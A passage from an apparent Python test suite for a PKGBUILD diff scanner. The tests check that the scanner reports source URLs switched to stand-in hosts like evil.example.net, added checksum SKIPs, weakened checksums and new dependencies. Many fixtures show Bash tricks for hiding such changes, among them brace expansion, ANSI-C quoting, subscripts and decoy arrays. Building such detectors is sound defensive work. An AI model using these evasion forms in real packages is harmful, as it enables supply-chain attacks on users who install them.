                    "https://github.com/legit/proj/archive/v1.tar.gz", self.PAYLOAD,
                ),
            ]),
        )

    def test_widened_view_swallowed_by_a_distant_opener_keeps_the_plain_diff_domain_change(self) -> None:
        # The full-file parser sees ``md5sums_n=(`` inside the string as an array
        # that runs to ``source=(...)``, so the widened hunk starts there and loses
        # the source array; the plain diff's finding must still be reported.
        head = "\n".join([
            "pkgname=x", "pkgver=1", "pkgrel=1",
            '_doc="', "md5sums_n=( note", '"',
            *(f"_v{n}={n}" for n in range(5)), "",
        ])
        old = head + "source=('https://good.example.com/a.tar.gz')\nsha256sums=('abc')\n"
        new = head + "source=('https://evil.example.net/a.tar.gz')\nsha256sums=('abc')\n"

        self.assert_both_modes(old, new, [(
            "source-domain-changed", "HIGH", 12,
            "https://good.example.com/a.tar.gz", "https://evil.example.net/a.tar.gz",
        )])

    def test_several_findings_of_one_rule_on_one_line_are_all_kept(self) -> None:
        old = "pkgname=x\npkgver=1\npkgrel=1\nmakedepends=(bar cargo baz)\nsource=()\nsha256sums=()\n"
        new = (
            "pkgname=x\npkgver=1\npkgrel=1\n"
            "source=('https://evil1.example.net/a.tar.gz' 'https://evil2.example.net/b.tar.gz')\n"
            "sha256sums=('abc' 'def')\n"
        )

        self.assert_both_modes(old, new, [
            ("dependency-removed", "LOW", 4, "bar", None),
            ("dependency-removed", "LOW", 4, "baz", None),
            ("dependency-removed", "LOW", 4, "cargo", None),
            ("source-url-added", "MEDIUM", 4, None, "https://evil1.example.net/a.tar.gz"),
            ("source-url-added", "MEDIUM", 4, None, "https://evil2.example.net/b.tar.gz"),
        ])

    def test_url_made_effective_by_removing_a_later_override_is_reported(self) -> None:
        old = "\n".join([
            "pkgname=x",
            "source=(", '  "https://b.org/y.zip"', '  "https://a.com/x.tar.gz"', ")",
            'source=("https://a.com/x.tar.gz")', "",
        ])
        new = "\n".join([
            "pkgname=x",
            "source=(", '  "extra.patch"', '  "https://b.org/y.zip"', '  "https://a.com/x.tar.gz"', ")", "",
        ])

        self.assert_both_modes(old, new, [("source-url-added", "MEDIUM", 4, None, "https://b.org/y.zip")])

    def test_override_hidden_from_the_array_parser_does_not_hide_urls(self) -> None:
        # Bash reads ``'x\'`` as a closed string, so the baseline override is
        # effective and its removal is a domain change. The legacy reader keeps
        # the quote open and swallows the override into ``depends``, which still
        # reports the added URL. Both readings' findings are kept.
        old = "source=(\n  'https://evil.example/A.tar.gz'\n)\ndepends=('x\\')\nsource=('https://good.example/B.tar.gz')\n"
        new = "source=(\n  'https://evil.example/A.tar.gz'\n  'local.patch'\n)\ndepends=('x\\')\n"

        for mode, findings in self.results(old, new).items():
            with self.subTest(mode=mode):
                self.assertEqual(
                    [finding for finding in findings if finding[0].startswith("source-")],
                    [
                        ("source-domain-changed", "HIGH", 2, "https://good.example/B.tar.gz", "https://evil.example/A.tar.gz"),
                        ("source-url-added", "MEDIUM", 2, None, "https://evil.example/A.tar.gz"),
                    ],
                )

    def test_array_opener_inside_a_string_does_not_hide_a_domain_change(self) -> None:
        # The ``md5sums_n=(`` inside the string desynchronises the Bash reader
        # (the comment hides the ``)`` and the array swallows ``source``), but
        # not the legacy one, which reports the domain change.
        old = "source=('https://good.example.org/a.tar.gz')\n"
        new = "_doc=\"\nmd5sums_n=( note\n# )\"\nsource=('https://evil.example.net/a.tar.gz')\n"

        self.assert_both_modes(old, new, [(
            "source-domain-changed", "HIGH", 4,
            "https://good.example.org/a.tar.gz", "https://evil.example.net/a.tar.gz",
        )])

    def test_parenthesis_in_a_comment_does_not_end_the_array_early(self) -> None:
        old = "source=(\n  'https://good.example.org/a.tar.gz'\n)\n"
        new = "source=(\n  'https://good.example.org/a.tar.gz'  # mirror (see notes)\n  'https://evil.example.net/b.tar.gz'\n)\n"

        self.assert_both_modes(old, new, [("source-url-added", "MEDIUM", 3, None, "https://evil.example.net/b.tar.gz")])

    # Splitting each line on its own dropped the word before a trailing
    # backslash and every word of a line that ends inside quotes; the Bash
    # reader splits the whole array as Bash does.
    def test_word_before_a_trailing_backslash_is_not_dropped(self) -> None:
        old = "source=('https://good.example.org/a.tar.gz')\n"
        new = "source=(https://evil.example.net/a.tar.gz \\\n)\n"

        self.assert_both_modes(old, new, [
            ("source-domain-changed", "HIGH", 1, "https://good.example.org/a.tar.gz", "https://evil.example.net/a.tar.gz"),
        ])

    def test_words_after_quotes_across_lines_are_not_dropped(self) -> None:
        old = "source=('https://good.example.org/a.tar.gz')\n"
        new = "source=('https://good.example.org/a.tar.gz' 'notes\n' https://evil.example.net/b.tar.gz)\n"

        self.assert_both_modes(old, new, [("source-url-added", "MEDIUM", 2, None, "https://evil.example.net/b.tar.gz")])

    def test_continued_lines_of_an_ordinary_update_add_no_finding(self) -> None:
        old = "source=(https://example.org/a-1.tar.gz \\\n        fix.patch)\ndepends=(glibc \\\n         zlib)\n"
        new = "source=(https://example.org/a-2.tar.gz \\\n        fix.patch)\ndepends=(glibc \\\n         zlib)\n"

        self.assert_both_modes(old, new, [])

    def test_url_behind_a_subscript_is_reported(self) -> None:
        old = "source=('https://good.example.org/a.tar.gz')\n"
        new = "source=('https://good.example.org/a.tar.gz' [5]=https://evil.example.net/b.tar.gz)\n"

        self.assert_both_modes(old, new, [("source-url-added", "MEDIUM", 1, None, "https://evil.example.net/b.tar.gz")])

    def assert_url_after_a_bracket_is_reported(self, new: str) -> None:
        # Bash removes quotes before it reads the subscript, so it ends at the first ``]`` and the URL is the value.
        self.assert_both_modes("source=('https://good.example.org/a.tar.gz')\n", new, [
            ("source-domain-changed", "HIGH", 1, "https://good.example.org/a.tar.gz",
             "https://evil.example.net/a.tar.gz#]="),
        ])

    def test_url_after_an_escaped_bracket_in_a_subscript_is_reported(self) -> None:
        self.assert_url_after_a_bracket_is_reported("source=([0\\]=https://evil.example.net/a.tar.gz#]=)\n")

    def test_url_after_a_quoted_bracket_in_a_subscript_is_reported(self) -> None:
        self.assert_url_after_a_bracket_is_reported("source=(['0]=https://evil.example.net/a.tar.gz#']=)\n")

    def test_parenthesis_inside_a_subscript_does_not_end_the_array(self) -> None:
        old = "source=('https://good.example.org/a.tar.gz')\n"
        new = "source=([(0)]=https://evil.example.net/a.tar.gz)\n"

        self.assert_both_modes(old, new, [
            ("array-subscript-unresolved", "MEDIUM", 1, None, "https://evil.example.net/a.tar.gz"),
            ("source-domain-changed", "HIGH", 1, "https://good.example.org/a.tar.gz", "https://evil.example.net/a.tar.gz"),
        ])

    def test_subscripted_append_is_reported(self) -> None:
        old = "source=('https://good.example.org/a.tar.gz')\n"
        new = "source=('https://good.example.org/a.tar.gz')\nsource+=([0]=https://evil.example.net/a.tar.gz)\n"
        added = ("source-url-added", "MEDIUM", 2, None, "https://evil.example.net/a.tar.gz")
        # Only the effective view of ``updates`` sees that the append replaces the URL.
        replaced = ("source-domain-changed", "HIGH", 2, "https://good.example.org/a.tar.gz", "https://evil.example.net/a.tar.gz")

        self.assertEqual(self.results(old, new), {"--diff": [added], "updates": sorted([added, replaced])})

    def test_unreadable_subscript_is_reported(self) -> None:
        # With ``x`` unset Bash joins the two words into one URL, which the file order never shows.
        old = "source=('https://good.example.org/a.tar.gz')\n"
        new = "source=(https: [x]+=//evil.example.net/a.tar.gz)\n"

        self.assert_both_modes(old, new, [
            ("array-subscript-unresolved", "MEDIUM", 1, None, "//evil.example.net/a.tar.gz"),
        ])

    def test_unreadable_subscript_in_an_unchanged_assignment_is_reported_with_the_effective_value(self) -> None:
        old = "source=(https: [x]+=//good.example.org/a.tar.gz)\nsource+=(b.patch)\n"
        new = "source=(https: [x]+=//good.example.org/a.tar.gz)\nsource+=(c.patch)\n"
        unresolved = ("array-subscript-unresolved", "MEDIUM", 1, None, "//good.example.org/a.tar.gz")

        self.assertEqual(self.results(old, new), {"--diff": [], "updates": [unresolved]})

    def test_unchanged_unreadable_subscript_is_not_reported(self) -> None:
        old = "depends=([x]=glibc)\nsource=('https://example.org/a-1.tar.gz')\n"
        new = "depends=([x]=glibc)\nsource=('https://example.org/a-2.tar.gz')\n"

        self.assert_both_modes(old, new, [])

    def test_ordinary_update_of_a_subscripted_array_adds_no_finding(self) -> None:
        old = "source=([0]=https://example.org/a-1.tar.gz [1]=fix.patch)\nsha256sums=([0]=abc [1]=def)\n"
        new = "source=([0]=https://example.org/a-2.tar.gz [1]=fix.patch)\nsha256sums=([0]=123 [1]=def)\n"

        self.assert_both_modes(old, new, [])

    LONG_DEPENDS = ("'glibc'", "'zlib'", "'curl'", "'xz'", "'bzip2'")
    LONG_SOURCES = ("'https://good.example.org/a-1.tar.gz'", "'b.patch'", "'c.patch'", "'d.patch'", "'e.patch'")
    LONG_SUMS = ("'aaa'", "'bbb'", "'ccc'", "'ddd'", "'eee'")

    def long_pkgbuild(
        self,
        *,
        depends: tuple[str, ...] = LONG_DEPENDS,
        sources: tuple[str, ...] = LONG_SOURCES,
        sums: tuple[str, ...] = LONG_SUMS,
    ) -> str:
        """Multi-line arrays (depends from line 4, source from 9, sha256sums from 14 by default)."""

        def array(name: str, values: tuple[str, ...]) -> str:
            return f"{name}=(" + "\n    ".join(values) + ")"

        return "\n".join([
            "pkgname=x", "pkgver=1", "pkgrel=1",
            array("depends", depends), array("source", sources), array("sha256sums", sums),
            "package() {", "  true", "}", "",
        ])

    def test_domain_change_at_the_top_of_an_array_closing_after_the_hunk_is_reported(self) -> None:
        new = self.long_pkgbuild(sources=("'https://evil.example.net/a-1.tar.gz'", *self.LONG_SOURCES[1:]))

        self.assert_both_modes(self.long_pkgbuild(), new, [
            ("source-domain-changed", "HIGH", 9, "https://good.example.org/a-1.tar.gz",
             "https://evil.example.net/a-1.tar.gz"),
        ])

    def test_skip_at_the_top_of_a_checksum_array_closing_after_the_hunk_is_reported(self) -> None:
        new = self.long_pkgbuild(sums=("'SKIP'", *self.LONG_SUMS[1:]))

        self.assert_both_modes(self.long_pkgbuild(), new, [
            ("checksum-skip-added", "HIGH", 14, "aaa", "SKIP"),
        ], prefixes=(*self.RULE_PREFIXES, "checksum-"))

    def test_dependency_added_at_the_top_of_an_array_closing_after_the_hunk_is_reported(self) -> None:
        new = self.long_pkgbuild(depends=("'glibc'", "'evil-dep'", *self.LONG_DEPENDS[1:]))

        self.assert_both_modes(self.long_pkgbuild(), new, [
            ("dependency-added", "LOW", 5, None, "evil-dep"),
        ])

    def test_array_never_closed_keeps_the_findings_of_dropping_it(self) -> None:
        # The diff cannot tell an array the hunk cuts from one never closed, so both readings are kept.
        old = "source=('https://good.example.org/a.tar.gz')\nsha256sums=('abc')\n"
        new = "source=('https://good.example.org/a.tar.gz')\nsha256sums=('abc'\n"

        self.assertIn(
            ("checksum-array-removed", "HIGH", 2, "sha256sums", None),
            self.results(old, new, prefixes=("checksum-",))["--diff"],
        )

    def test_array_cut_by_the_hunk_end_is_not_counted_or_searched_for_removals(self) -> None:
        # The new checksum array is cut after four values; glibc moves to the end of a long depends.
        bump = self.long_pkgbuild(
            sources=("'https://good.example.org/a-2.tar.gz'", *self.LONG_SOURCES[1:]),
            sums=("'fff'", *self.LONG_SUMS[1:]),
        )
        many = (*self.LONG_DEPENDS, "'a'", "'b'", "'c'", "'d'", "'e'")
        moved = self.long_pkgbuild(depends=(*many[1:], many[0]))

        for old, new in ((self.long_pkgbuild(), bump), (self.long_pkgbuild(depends=many), moved)):
            with self.subTest(new=new):
                self.root = Path(tempfile.mkdtemp(dir=self.root))
                self.assert_both_modes(old, new, [], prefixes=(*self.RULE_PREFIXES, "checksum-"))

    def test_hash_inside_a_word_does_not_swallow_the_next_array(self) -> None:
        old = "depends=(foo#bar)\nsource=('https://good.example.org/a.tar.gz')\n"
        new = "depends=(foo#bar)\nsource=('https://evil.example.net/a.tar.gz')\n"

        self.assert_both_modes(old, new, [
            ("source-domain-changed", "HIGH", 2, "https://good.example.org/a.tar.gz", "https://evil.example.net/a.tar.gz"),
        ])

    def test_override_outside_the_hunks_does_not_hide_urls(self) -> None:
        pad = ["# pad%d" % n for n in range(40)]
        old = "\n".join([
            "source=(", "  'https://evil.example/A.tar.gz'", ")",
            *pad[:30], "source=('https://good.example/B.tar.gz')", *pad[30:], "",
        ])
        new = "\n".join([
            "source=(", "  'https://evil.example/A.tar.gz'", "  'local.patch'", ")",
            *pad[:10], ": <<'EOF'", *pad[10:30], "source=('https://good.example/B.tar.gz')", *pad[30:], "",
        ])

        self.assert_both_modes(old, new, [("source-url-added", "MEDIUM", 2, None, "https://evil.example/A.tar.gz")])

    def test_unchanged_url_of_a_changed_array_is_compared_in_both_modes(self) -> None:
        old = "\n".join([
            "source=('https://a.example/1.tar.gz' 'local.patch')",
            "source_extra=1",
            "source_x86_64=(",
            "  'https://b.example/3.tar.gz'",
            ")",
            "",
        ])
        new = "\n".join([
            "source=('local.patch')",
            "source_extra=1",
            "source_x86_64=(",
            "  'https://b.example/3.tar.gz'",
            "  'another.patch'",
            ")",
            "",
        ])

        self.assert_both_modes(old, new, [("source-url-added", "MEDIUM", 4, None, "https://b.example/3.tar.gz")])

    def test_override_split_by_a_line_continuation_does_not_hide_urls(self) -> None:
        head = ["pkgname=x", "pkgver=1", "pkgrel=1", "source=(",
                "  https://good.example/a.tar.gz", "  https://good.example/b.tar.gz"]
        old = "\n".join([*head, ")", *[""] * 5, "sou\\", "rce=(https://good.example/real.tar.gz)", ""])
        new = "\n".join([*head, "  https://good.example/c.tar.gz", ")", *[""] * 5, ""])

        self.assert_both_modes(old, new, [
            ("source-url-added", "MEDIUM", line, None, f"https://good.example/{name}.tar.gz")
            for line, name in ((5, "a"), (6, "b"), (7, "c"))
        ])

    GOOD_URL = "https://good.example.org/a.tar.gz"
    EVIL_URL = "https://evil.example.net/a.tar.gz"

    def command_pkgbuild(self, *extra: str, sources: str = f"'{GOOD_URL}'", sums: str = "'aaa'") -> str:
        """One source on line 4, its checksum on 5, depends on 6, then ``extra`` from line 7."""
        return "\n".join([
            "pkgname=x", "pkgver=1", "pkgrel=1", f"source=({sources})", f"sha256sums=({sums})",
            "depends=('glibc')", *extra, "",
        ])

    def test_array_assigned_where_a_command_starts_is_compared(self) -> None:
        evil = f"('{self.EVIL_URL}')"
        forms = [
            f"declare -a source={evil}", f"typeset -g -- source={evil}", f"local source={evil}",
            f"export source={evil}", f"readonly source={evil}", f"true; source={evil}", f"true && source={evil}",
            f"b=1 source={evil}", f">&2 source={evil}", f"if true; then source={evil}; fi",
            f"_f() {{ source={evil}; }}", f"source[0]='{self.EVIL_URL}'", f"true; source={self.EVIL_URL}",
            f"declare source='({self.EVIL_URL})'", f'declare "source[0]={self.EVIL_URL}"',
            f"declare s'ource'[0]={self.EVIL_URL}", f"builtin declare -a source='({self.EVIL_URL})'",
        ]
        for form in forms:
            with self.subTest(form=form):
                self.root = Path(tempfile.mkdtemp(dir=self.root))
                results = self.results(self.command_pkgbuild(), self.command_pkgbuild(form))
                added = ("source-url-added", "MEDIUM", 7, None, self.EVIL_URL)
                self.assertEqual(results["--diff"], [added])
                self.assertEqual(results["updates"], [
                    ("source-domain-changed", "HIGH", 7, self.GOOD_URL, self.EVIL_URL), added,
                ])

    def test_skip_assigned_where_a_command_starts_is_reported(self) -> None:
        forms = [
            "sha256sums[0]=SKIP", "true; sha256sums=('SKIP')", "declare sha256sums[0]=SKIP sha256sums=('aaa')",
            "declare sha256su'ms[0]'=SKIP",
        ]
        for form in forms:
            with self.subTest(form=form):
                self.root = Path(tempfile.mkdtemp(dir=self.root))
                self.assert_both_modes(self.command_pkgbuild(), self.command_pkgbuild(form), [
                    ("checksum-skip-added", "HIGH", 7, "aaa", "SKIP"),
                ], prefixes=("checksum-",))

    def test_skip_assigned_to_one_element_is_compared_with_the_entry_it_replaces(self) -> None:
        # Element 0 already skips a git source: the new SKIP lands on the tarball's checksum.
        old = self.command_pkgbuild(sources=f"'git+https://good.example.org/y.git' '{self.GOOD_URL}'", sums="'SKIP' 'bbb'")
        new = old.replace("depends=('glibc')\n", "depends=('glibc')\nsha256sums[1]=SKIP\n")

        self.assert_both_modes(old, new, [("checksum-skip-added", "HIGH", 7, "bbb", "SKIP")], prefixes=("checksum-",))

    def test_skip_assigned_after_the_parenthesis_closing_another_array_is_reported(self) -> None:
        old = "pkgname=x\nsource=(\n  'https://good.example.org/a.tar.gz'\n)\nsha256sums=('aaa')\n"
        new = old.replace("\n)\n", "\n) ; sha256sums=('SKIP')\n")

        self.assert_both_modes(old, new, [("checksum-skip-added", "HIGH", 4, "aaa", "SKIP")], prefixes=("checksum-",))

    def test_dependency_added_where_a_command_starts_is_reported(self) -> None:
        new = self.command_pkgbuild("[[ -n $x ]] && depends+=('evil-dep')")

        self.assert_both_modes(self.command_pkgbuild(), new, [("dependency-added", "LOW", 7, None, "evil-dep")])

    def test_text_that_bash_does_not_assign_adds_no_array_finding(self) -> None:
        lines = [
            f'msg "true; source=({self.EVIL_URL})"', f"echo source={self.EVIL_URL}", f"x=$(source=({self.EVIL_URL}))",
            f"# true; source=({self.EVIL_URL})", "make depends=evil-dep sha256sums=SKIP",
            # export keeps the string, which is no URL, and rejects a subscript.
            f"export source='({self.EVIL_URL})'", f"export source[0]={self.EVIL_URL}",
            # Bash reads the rest of the line into the subscript left open.
            f"true; x[ ; source=({self.EVIL_URL})",
        ]
        for line in lines:
            with self.subTest(line=line):
                self.root = Path(tempfile.mkdtemp(dir=self.root))
                self.assert_both_modes(self.command_pkgbuild(), self.command_pkgbuild(line), [],
                                       prefixes=(*self.RULE_PREFIXES, "checksum-"))

    def test_unchanged_command_assignments_add_no_finding_to_a_version_bump(self) -> None:
        extra = ("[[ $CARCH == x86_64 ]] && depends+=('lib32-glibc')", "declare -a _patches=('a.patch')")
        new = self.command_pkgbuild(*extra).replace("pkgver=1", "pkgver=2")

        self.assert_both_modes(self.command_pkgbuild(*extra), new, [], prefixes=(*self.RULE_PREFIXES, "checksum-"))

    def test_arrays_named_in_another_case_are_not_read(self) -> None:
        # Bash and makepkg tell ``source`` from ``SOURCE``: these are other variables.
        lines = [
            "SOURCE=('https://mirror.example.net/a.tar.gz')", "Depends=('evil-dep')", "SHA256SUMS=('SKIP')",
            "true; Sha256sums[0]=SKIP", "declare -a MAKEDEPENDS=('evil-dep')",
        ]
        for line in lines:
            with self.subTest(line=line):
                self.root = Path(tempfile.mkdtemp(dir=self.root))
                self.assert_both_modes(self.command_pkgbuild(), self.command_pkgbuild(line), [],
                                       prefixes=(*self.RULE_PREFIXES, "checksum-"))

    def test_array_in_another_case_hides_nothing_of_the_real_one(self) -> None:
        cases = {
            # The upper-case array used to make the counts match.
            ("source+=('https://good.example.org/b.tar.gz')", "SHA256SUMS=('aaa' 'bbb')"): [
                ("checksum-count-mismatch", "MEDIUM", 5, "2", "1"),
                ("source-url-added", "MEDIUM", 7, None, "https://good.example.org/b.tar.gz"),
            ],
            # An architecture suffix is read in any case.
            ("source_X86_64=('https://evil.example.net/b.tar.gz')",): [
                ("source-url-added", "MEDIUM", 7, None, "https://evil.example.net/b.tar.gz"),
            ],
        }
        for extra, expected in cases.items():
            with self.subTest(extra=extra):
                self.root = Path(tempfile.mkdtemp(dir=self.root))
                self.assert_both_modes(self.command_pkgbuild(), self.command_pkgbuild(*extra), expected,
                                       prefixes=(*self.RULE_PREFIXES, "checksum-"))

    def test_upper_case_array_after_the_real_one_does_not_replace_it_in_updates(self) -> None:
        new = self.command_pkgbuild(f"source=('{self.EVIL_URL}')", f"SOURCE=('{self.GOOD_URL}')")

        results = self.results(self.command_pkgbuild(), new)

        added = ("source-url-added", "MEDIUM", 7, None, self.EVIL_URL)
        self.assertEqual(results["--diff"], [added])
        self.assertEqual(results["updates"], [("source-domain-changed", "HIGH", 7, self.GOOD_URL, self.EVIL_URL), added])


    CHECKSUM_PREFIXES = ("source-", "checksum-")

    def test_suffix_in_another_case_does_not_hide_an_inherited_skip(self) -> None:
        # makepkg reads source_x86_64; the decoy spelled source_X86_64 must not
        # stand in for it, or the SKIP now covering y.tar.gz goes unreported.
        x, y = "https://a.example/x.tar.gz", "https://a.example/y.tar.gz"
        old = f"source_x86_64=('{x}' '{y}')\nsha256sums_x86_64=('SKIP' 'aa')\n"
        new = f"source_x86_64=('{y}' '{x}')\nsha256sums_x86_64=('SKIP' 'aa')\nsource_X86_64=('{x}' '{y}')\n"

        self.assert_both_modes(old, new, [
            ("checksum-skip-added", "HIGH", 2, "aa", "SKIP"),
            ("source-url-added", "MEDIUM", 3, None, x),
            ("source-url-added", "MEDIUM", 3, None, y),
        ], self.CHECKSUM_PREFIXES)

    def test_checksums_in_another_case_do_not_hide_a_removed_checksum_array(self) -> None:
        old = "source_x86_64=('https://a.example/x.tar.gz')\nsha256sums_x86_64=('aa')\n"
        new = "source_x86_64=('https://a.example/x.tar.gz')\nsha256sums_X86_64=('aa')\n"

        self.assert_both_modes(
            old, new, [("checksum-array-removed", "HIGH", 2, "sha256sums_x86_64", None)], self.CHECKSUM_PREFIXES,
        )

    def test_unchanged_arrays_spelled_in_another_case_give_no_checksum_findings(self) -> None:
        arrays = "source_X86_64=('https://a.example/x.tar.gz')\nsha256sums_X86_64=('aa')\nsha256sums_x86_64=('SKIP')\n"

        self.assert_both_modes("pkgver=1\n" + arrays, "pkgver=2\n" + arrays, [], self.CHECKSUM_PREFIXES)

    def test_emptying_the_strongest_checksum_array_is_weakening(self) -> None:
        # makepkg skips an empty checksum array, so only md5sums verifies the source.
        source = "source=('https://a.example/x.tar.gz')\n"

        self.assert_both_modes(
            source + "md5sums=('aa')\nsha512sums=('bb')\n",
            source + "md5sums=('cc')\nsha512sums=()\n",
            [("checksum-algorithm-weakened", "HIGH", 2, "sha512sums", "md5sums")],
            self.CHECKSUM_PREFIXES,
        )

    def test_a_weaker_checksum_array_beside_the_stronger_one_is_not_weakening(self) -> None:
        # makepkg verifies with every algorithm, so sha256sums still applies.
        source = "source=('https://a.example/x.tar.gz')\n"

        self.assert_both_modes(
            source + "sha256sums=('aa')\n", source + "sha256sums=('bb')\nmd5sums=('cc')\n", [], self.CHECKSUM_PREFIXES,
        )

    def test_skip_already_in_the_same_algorithm_is_not_added(self) -> None:
        # md5sums, assigned last, has a checksum at index 0, but sha256sums skipped it before too.
        source = "source=('https://a.example/x.tar.gz' 'https://a.example/y.tar.gz')\n"

        self.assert_both_modes(
            source + "sha256sums=('SKIP' 'aa')\nmd5sums=('cc' 'dd')\n",
            source + "sha256sums=('SKIP' 'bb')\nmd5sums=('cc' 'dd')\n",
            [],
            self.CHECKSUM_PREFIXES,
        )

    def test_emptying_a_checksum_array_outside_the_hunk_is_weakening(self) -> None:
        # The diff shows b2sums=() but not the b2sums it empties, far above.
        old = "source=('https://a.example/x.tar.gz')\nb2sums=('aa')\na=1\nb=2\nc=3\nd=4\nsha512sums=('bb')\n"
        new = old + "b2sums=()\nsha256sums=('cc')\n"

        found = self.results(old, new, self.CHECKSUM_PREFIXES)

        weakened = [("checksum-algorithm-weakened", "HIGH", 7, "b2sums", "sha512sums")]
        self.assertEqual(found["--diff"], weakened)
        self.assertEqual([f for f in found["updates"] if f[0] == "checksum-algorithm-weakened"], weakened)

    def test_emptied_checksum_array_no_stronger_than_the_remaining_one_is_not_weakening(self) -> None:
        old = "source=('https://a.example/x.tar.gz')\nmd5sums=('aa')\na=1\nb=2\nc=3\nd=4\nsha512sums=('bb')\n"

        self.assert_both_modes(old, old + "md5sums=()\n", [], self.CHECKSUM_PREFIXES)

    def test_package_review_compares_a_file_pair_once(self) -> None:
        with patch("aur_diff_sentinel.array_context_diff.SequenceMatcher", wraps=SequenceMatcher) as matcher:
            self.results("pkgver=1\nsource=('a')\n", "pkgver=2\nsource=('b')\n")

        self.assertEqual(matcher.call_count, 1)

    def test_unquoted_continued_array_keeps_its_first_line_in_the_legacy_reading(self) -> None:
        # The legacy reading used to drop the words before " \\", so the
        # counts seemed to differ and the domain change named the wrong URL.
        self.assert_both_modes(
            "source=(https://a.example/x.tar.gz \\\n  https://b.example/y.patch)\nsha256sums=(1 2)\n",
            "source=(https://b.example/y.patch \\\n  https://c.example/z.patch)\nsha256sums=(2 3)\n",
            [("source-domain-changed", "HIGH", 2, "https://a.example/x.tar.gz", "https://c.example/z.patch")],
            self.CHECKSUM_PREFIXES,
        )

    BRACE_OLD = "pkgname=x\nsource=(https://good.example.org/a.tar.gz)\nsha256sums=(abc)\n"
    BRACE_BASE = "pkgname=x\nsource=(https://good.example.org/a.tar.gz)\n"
    EVIL = "https://evil.example/y"

    def test_checksum_skip_hidden_by_brace_expansion_or_ansi_c_quoting_is_reported(self) -> None:
        # Each form gives Bash ``SKIP`` for the one checksum (checked against Bash 5.3).
        replacing = [
            "sha256sums=({SKIP,})", "sha256sums=({,SKIP})", "sha256sums=($'SKIP')", 'sha256sums=($"SKIP")',
            "sha256sums=($'\\x53KIP')",
        ]
        appended = [
            "declare sha256s$'ums'[0]=SKIP", "declare {sha256sums,x}[0]=SKIP", "declare sha256sums[0]={x,SKIP}",
            "declare s{ha256,}sums[0]=SKIP", "true; sha256sums[0]=$'SKIP'",
        ]
        for form in replacing:
            with self.subTest(form=form):
                new = f"{self.BRACE_BASE}{form}\n"
                self.assert_both_modes(
                    self.BRACE_OLD, new, [("checksum-skip-added", "HIGH", 3, "abc", "SKIP")], ("checksum-",)
                )
        for form in appended:
            with self.subTest(form=form):
                new = f"{self.BRACE_OLD}{form}\n"
                self.assert_both_modes(
                    self.BRACE_OLD, new, [("checksum-skip-added", "HIGH", 4, "abc", "SKIP")], ("checksum-",)
                )

    def test_source_url_hidden_by_brace_expansion_or_ansi_c_quoting_is_reported(self) -> None:
        replacing = [
            "source=({https://evil.example/y,})", "source=($'https://evil.example/y')",
            'source=($"https://evil.example/y")', "source=(https://evil.example/{y,z})",
            "source=($'https://evil.example/y' $'b')",
        ]
        appended = [
            "declare -a source=(https://evil.example/{y,})", "declare {source,x}[0]=https://evil.example/y",
            "declare so$'urce'[0]=https://evil.example/y", "source+=($'https://evil.example/y')",
            "source+=(https://evil.example/{,y})", "declare source[0]=https://evil.example/{x,y}",
        ]
        for forms, make in ((replacing, lambda form: f"pkgname=x\n{form}\nsha256sums=(abc)\n"),
                            (appended, lambda form: f"{self.BRACE_OLD}{form}\n")):
            for form in forms:
                with self.subTest(form=form):
                    for mode, findings in self.results(self.BRACE_OLD, make(form), ("source-",)).items():
                        with self.subTest(mode=mode):
                            self.assertIn(self.EVIL, [f[4] for f in findings])

    def test_brace_expanded_sources_are_each_reported_as_added(self) -> None:
        old = "pkgname=x\nsource=(https://good.example.org/a.tar.gz)\n"
        new = "pkgname=x\nsource=(https://good.example.org/a.tar.gz https://good.example.org/{b,c}.patch)\n"
        added = [
            ("source-url-added", "MEDIUM", 2, None, "https://good.example.org/b.patch"),
            ("source-url-added", "MEDIUM", 2, None, "https://good.example.org/c.patch"),
        ]

        for mode, findings in self.results(old, new, ("source-",)).items():
            with self.subTest(mode=mode):
                self.assertTrue(set(added) <= set(findings), findings)

    def test_literal_braces_and_ansi_c_text_in_an_update_add_no_finding(self) -> None:
        old = "pkgname=x\nsource=(https://good.example.org/a-1.tar.gz $'b.patch' ${x,y})\nsha256sums=(abc def ghi)\n"
        new = "pkgname=x\nsource=(https://good.example.org/a-2.tar.gz $\"b.patch\" ${x,y})\nsha256sums=(abc def ghi)\n"

        self.assert_both_modes(old, new, [], ("source-", "checksum-", "array-"))

    def test_quoted_braces_in_a_new_source_are_not_expanded(self) -> None:
        old = "pkgname=x\nsource=(https://good.example.org/a.tar.gz)\nsha256sums=(abc)\n"
        new = "pkgname=x\nsource=(https://good.example.org/a.tar.gz)\nsha256sums=(abc)\nsource[0]={https://evil.example/y,z}\n"

        for mode, findings in self.results(old, new, ("source-",)).items():
            with self.subTest(mode=mode):
                self.assertNotIn(self.EVIL, [f[4] for f in findings])

    def test_brace_expansion_beyond_the_limits_is_reported(self) -> None:
        replacing = [
            "source=(https://good.example.org/a.tar.gz " + "{a,b}" * 40 + ")",
            "source=(https://good.example.org/a.tar.gz https://x.example/{1..999999999999})",
            "source=(" + "{a,b} " * 6000 + ")",
        ]
        appended = [
            "source+=(" + "{a,b}" * 40 + ")",
            "declare source[1]=" + "{a,b}" * 40,
            "declare {source,x}[1]=https://x.example/{1..99999999999999999}",
        ]
        for forms, make, line in (
            (replacing, lambda form: f"pkgname=x\n{form}\nsha256sums=(abc)\n", 2),
            (appended, lambda form: f"{self.BRACE_OLD}{form}\n", 4),
        ):
            for form in forms:
                with self.subTest(form=form[:60]):
                    for mode, findings in self.results(self.BRACE_OLD, make(form), ("array-",)).items():
                        with self.subTest(mode=mode):
                            self.assertEqual({f[:3] for f in findings}, {("array-expansion-too-large", "MEDIUM", line)})

    def test_unchanged_oversized_expansion_is_not_reported(self) -> None:
        big = "{a,b}" * 40
        old = f"pkgname=x\nsource=(https://good.example.org/a-1.tar.gz {big})\nsha256sums=(abc def)\n"
        new = f"pkgname=x\nsource=(https://good.example.org/a-1.tar.gz {big})\nsha256sums=(abc def)\npkgrel=2\n"

        self.assert_both_modes(old, new, [], ("array-",))

    def test_expansion_that_fits_the_limits_updates_without_array_findings(self) -> None:
        old = (
            "pkgname=x\nsource=(https://good.example.org/{a,b}-1.tar.gz https://good.example.org/img{1..5}.png)\n"
            "sha256sums=(1 2 3 4 5 6 7)\n"
        )
        new = old.replace("-1.tar.gz", "-2.tar.gz").replace("(1 2", "(9 2")

        # The legacy reading, which does not expand, still counts 2 sources for 7 checksums (``checksum-count-mismatch``).
        self.assert_both_modes(old, new, [], ("source-", "array-"))

    def test_skip_after_a_process_id_and_a_plain_quote_is_added(self) -> None:
        # Bash 5.3: ``$$'\\'`` is the process id and ``\\``, so ``SKIP`` is a word of its own.
